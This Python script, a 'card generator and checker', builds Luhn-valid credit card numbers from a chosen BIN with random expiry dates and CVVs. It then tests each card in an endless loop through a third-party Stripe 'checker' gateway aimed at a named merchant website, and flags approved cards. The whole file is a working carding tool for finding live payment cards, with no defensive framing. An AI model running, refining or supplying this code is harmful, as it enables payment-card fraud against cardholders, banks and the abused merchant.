import requests
import json
import time
import random
from urllib.parse import quote_plus

class CardGenerator:
    def __init__(self, bin_number):
        self.bin_number = bin_number
        self.generated_count = 0
        self.approved_count = 0
        self.declined_count = 0
        self.error_count = 0
        self.is_running = False
        
    def calculate_luhn(self, digits):
        """Calculate the Luhn checksum for a credit card number"""
        reversed_digits = [int(d) for d in digits[::-1]]
        sum_digits = 0
        
        for i, digit in enumerate(reversed_digits):
            if i % 2 == 0:
                doubled = digit * 2
                if doubled > 9:
                    doubled -= 9
                sum_digits += doubled
            else:
                sum_digits += digit
                
        return (10 - (sum_digits % 10)) % 10

    def generate_card(self):
        """Generate a valid credit card number based on BIN"""
        # Generate remaining digits (16 total - 6 BIN digits = 10 digits)
        remaining = ''.join([str(random.randint(0, 9)) for _ in range(9)])  # 9 digits
        
        # Calculate checksum using Luhn algorithm
        card_without_checksum = self.bin_number + remaining
        checksum = self.calculate_luhn(card_without_checksum)
        
        # Full card number
        card_number = card_without_checksum + str(checksum)
        
        # Generate random expiration date (month: 01-12, year: 25-30)
        month = f"{random.randint(1, 12):02d}"
        year = random.randint(25, 30)  # 2025-2030
        
        # Generate random CVV (3 digits)
        cvv = f"{random.randint(100, 999)}"
        
        self.generated_count += 1
        
        return {
            "number": card_number,
            "expiry_month": month,
            "expiry_year": f"20{year}",
            "cvv": cvv
        }

    def check_card(self, card):
        """Check a card using the Stripe API"""
        # Format card data for the API
        cc_field = quote_plus(f"{card['number']}|{card['expiry_month']}|{card['expiry_year']}|{card['cvv']}")
        url = f"https://stripe.stormx.pw/gateway=autostripe/key=darkboy/site=buildersdiscountwarehouse.com.au/cc={cc_field}"
        
        try:
            response = requests.get(
                url,
                headers={
                    "User-Agent": "MyApp/1.0",
                    "Authorization": "Bearer your_token_here"
                },
                timeout=30  # 30 seconds timeout
            )
            
            # Return the JSON response
            return response.json()
            
        except requests.exceptions.Timeout:
            return {"error": "Request timed out"}
        except requests.exceptions.HTTPError as e:
            return {"error": f"HTTP error: {e}"}
        except requests.exceptions.RequestException as e:
            return {"error": f"Request failed: {e}"}
        except json.JSONDecodeError:
            return {"error": "Invalid JSON response"}

    def is_approved(self, result):
        """Check if the card was approved based on the response"""
        if "error" in result:
            return False
        # Check common approval indicators
        if "approved" in result and result["approved"]:
            return True
        if "success" in result and result["success"]:
            return True
        if "status" in result and result["status"] == "approved":
            return True
        return False

    def run(self, delay=2.0):
        """Run the unlimited card generation and checking"""
        self.is_running = True
        print("=== Unlimited Card Generator & Checker ===")
        print("Press Ctrl+C to stop")
        print("-" * 50)
        
        try:
            while self.is_running:
                # Generate a card
                card = self.generate_card()
                print(f"[{self.generated_count}] Card: {card['number']} | {card['expiry_month']}/{card['expiry_year']} | {card['cvv']}")
                
                # Check the card
                print("Checking card...")
                result = self.check_card(card)
                
                # Update counters
                if "error" in result:
                    self.error_count += 1
                elif self.is_approved(result):
                    self.approved_count += 1
                    print("*** APPROVED CARD FOUND! ***")
                else:
                    self.declined_count += 1
                
                # Display result
                print("Response:")
                print(json.dumps(result, indent=2))
                print(f"Stats: Generated: {self.generated_count} | Approved: {self.approved_count} | Declined: {self.declined_count} | Errors: {self.error_count}")
                print("-" * 50)
                
                # Wait before generating next card
                if self.is_running:
                    time.sleep(delay)
                    
        except KeyboardInterrupt:
            print("\nStopping card generation...")
            self.is_running = False
        finally:
            self.print_summary()

    def stop(self):
        """Stop the card generation"""
        self.is_running = False

    def print_summary(self):
        """Print a summary of the generation session"""
        print("\n=== Generation Summary ===")
        print(f"Total cards generated: {self.generated_count}")
        print(f"Approved cards: {self.approved_count}")
        print(f"Declined cards: {self.declined_count}")
        print(f"Errors: {self.error_count}")
        print("==========================")

def main():
    """Main function to run the unlimited card generator"""
    print("=== Unlimited Card Generator & Checker ===")
    
    # Get BIN from user
    bin_number = input("Enter 6-digit BIN: ").strip()
    
    # Validate BIN
    if len(bin_number) != 6 or not bin_number.isdigit():
        print("Invalid BIN. Please enter a 6-digit number.")
        return
    
    # Get delay between cards
    try:
        delay_input = input("Enter delay between cards (seconds) [2]: ") or "2"
        delay = float(delay_input)
        if delay < 0:
            delay = 2.0
    except ValueError:
        delay = 2.0
    
    # Create generator and run
    generator = CardGenerator(bin_number)
    generator.run(delay)

if __name__ == "__main__":
    main()
